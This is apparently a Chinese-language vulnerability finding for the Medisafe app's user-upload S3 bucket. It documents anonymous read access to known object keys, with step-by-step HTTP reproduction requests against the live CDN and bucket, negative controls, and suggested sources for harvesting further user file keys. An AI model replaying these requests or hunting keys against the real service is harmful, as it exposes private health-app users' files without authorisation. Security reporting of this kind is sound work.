# Medisafe 用户上传桶 S3 对象匿名可读（known-key 直读）

finding_id: 1206 / task#28
entry_point: `https://user-cdn.medisafe.com/{env}/{userId}/{catalogue}/{filename}`

## 1. 结论

S3 桶 `medisafe-user-uploads` 的 **GetObject 对匿名开放**（对象级 ACL / bucket policy 公开）。
CloudFront 分发域 `user-cdn.medisafe.com` 与源桶 `medisafe-user-uploads.s3.amazonaws.com` 均可**无 Authorization、无 X-Amz-* 签名参数**直接取对象。

- **有**：匿名按已知键读取任意已存在对象。
- **无**：ListBucket（不可批量枚举）；对不存在的键也返回 `AccessDenied`，因此不构成键存在性 oracle。

键模板（App 硬编码 CDN URL 与预签名接口返回的 full_path 一致）：

```
{env}/{userId}/{catalogue}/{filename}
env       = prd | stg
catalogue = custom_profile_image | tracker 类附件目录 | ...
filename  = 客户端可控，无随机前缀
```

bucket 内实际路径为 `medisafe-user-uploads/{env}/{userId}/{catalogue}/{filename}`，CDN 上省略桶名前缀。

## 2. 复现步骤

### 2.1 取得真实键模板（需一个账号，可匿名注册）

```
POST /api/v3/user/<SELF_ID>/file/tracker-item-presigned-upload-url HTTP/1.1
Host: api.medisafeproject.com
Authorization: Bearer <RS256 accessToken>
Installation-Id: 11111111-2222-4333-8444-555555555555
Content-Type: application/json
Content-Encoding: gzip

{"client_entity_version":1793997480612,"filenames":[{"filename":"custom_<SELF_ID>_custom_profile_image","folder":"custom_profile_image","content_type":"image/jpeg","content_length":4096}]}
```

响应：

```json
{"urls":[{"full_path":"medisafe-user-uploads/prd/31946159/custom_profile_image/custom_31946159_custom_profile_image",
          "sanitized_folder":"custom_profile_image",
          "sanitized_filename":"custom_31946159_custom_profile_image",
          "url":"https://medisafe-user-uploads.s3.amazonaws.com/prd/31946159/...?X-Amz-Signature=..."}]}
```

注意：body 必须 gzip 压缩 + `Content-Encoding: gzip`；签名 `SignedHeaders=content-length;content-type;host`。

### 2.2 写入（仅为自证该键真实存在，可选）

```
PUT <上一步 url> HTTP/1.1
Content-Type: image/jpeg
Content-Length: 4096

<4096 字节二进制>
```

→ `HTTP/1.1 200 OK`。缺 Content-Type 或长度不符 → `SignatureDoesNotMatch`。

### 2.3 匿名直读（核心判据）

```
GET /prd/31946159/custom_profile_image/custom_31946159_custom_profile_image HTTP/1.1
Host: user-cdn.medisafe.com
（无 Authorization，无任何 X-Amz-* 参数）
```

```
HTTP/1.1 200 OK
Content-Type: image/jpeg
Content-Length: 4096
Server: AmazonS3
Last-Modified: Fri, 06 Nov 2026 20:41:47 GMT
```

### 2.4 剥离 CDN 归因

```
GET /prd/31946159/custom_profile_image/custom_31946159_custom_profile_image HTTP/1.1
Host: medisafe-user-uploads.s3.amazonaws.com
```

→ 同样 `200 / 4096 bytes / image/jpeg`，说明公开点在桶本身，不是 CDN 缓存或 CDN 鉴权缺失。

## 3. 定界（阴性对照）

| 请求 | 结果 | 含义 |
|---|---|---|
| `GET user-cdn.medisafe.com/prd/<self>/.../_THUMB` | 403 AccessDenied | 不存在对象 = AccessDenied |
| `GET user-cdn.medisafe.com/prd/<victimId>/...`（15 个不同 victimId） | 403 AccessDenied | 无法按 userId 枚举他人 |
| `GET bucket.s3.amazonaws.com/?list-type=2` | 403 AccessDenied | 无 ListBucket |

因此本漏洞的成立条件是「**已知真实键**」，不是「任意用户数据可遍历」。

## 4. 判据清单

1. 无凭据 GET 返回 200，且 `Server: AmazonS3`；
2. `Content-Length` 与本地上传字节数一致、`Content-Type` 与上传一致；
3. 直连源桶同样 200（排除 CDN 缓存）；
4. 换随机/他人键 403（排除全桶公开+列举）；
5. `?list-type=2` 403（确认不可枚举）。

## 5. 影响与后续

- 任何泄露或可推测的用户文件键（个人头像、tracker 附件等）可被未授权读取；
- `folder` 与 `filename` 由客户端控制、无随机前缀，若某客户端把手机号/邮箱等 PII 编进 filename，则可直接由 PII 反查对象；
- 后续优先找键来源：App/前端硬编码 CDN URL、分享链接、客服工单附件、崩溃日志、旧版客户端离线缓存；再按 catalogue 名替换尝试。

## 6. 失败常见原因

- 403：env/catalogue/filename 拼错、对象已删、或该目录走私有桶；AccessDenied 无法区分「不存在」与「无权限」。
- 200 但 body 为 HTML/XML：打到 CloudFront 错误页或 SPA 回落，看 Content-Type 与字节数。
- PUT 报 SignatureDoesNotMatch：Content-Type/Length 未按签名原值发送，或代理改写 Host。
- 本机 TUN/fake-IP/全局代理：必须 `--noproxy '*'`（Python 用 `trust_env=False`），否则判定失真。